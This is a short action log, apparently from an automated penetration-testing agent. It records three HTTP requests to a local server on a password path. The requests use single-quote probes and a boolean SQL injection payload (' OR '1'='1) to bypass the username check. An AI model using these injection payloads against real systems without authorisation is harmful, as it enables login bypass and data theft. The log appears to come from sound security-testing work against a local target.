# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"get_password_quote","params":{"max-body-size":800,"redirect-times":0,"timeout":10,"url":"http://127.0.0.1:33047/password/test%27"},"reason":"路径 username 单引号探测","tool_name":"do_http_request"},{"identifier":"post_password_quote","params":{"form":{"password":"test"},"method":"POST","redirect-times":0,"save-packet":true,"timeout":10,"url":"http://127.0.0.1:33047/password/test%27"},"reason":"带引号用户名 POST 密码校验","tool_name":"do_http_request"},{"identifier":"post_password_or_true","params":{"form":{"password":"test"},"method":"POST","redirect-times":0,"save-packet":true,"timeout":10,"url":"http://127.0.0.1:33047/password/test%27%20OR%20%271%27%3D%271"},"reason":"布尔注入尝试绕过用户名查询","tool_name":"do_http_request"}],"identifier":"password_path_sqli"}
```

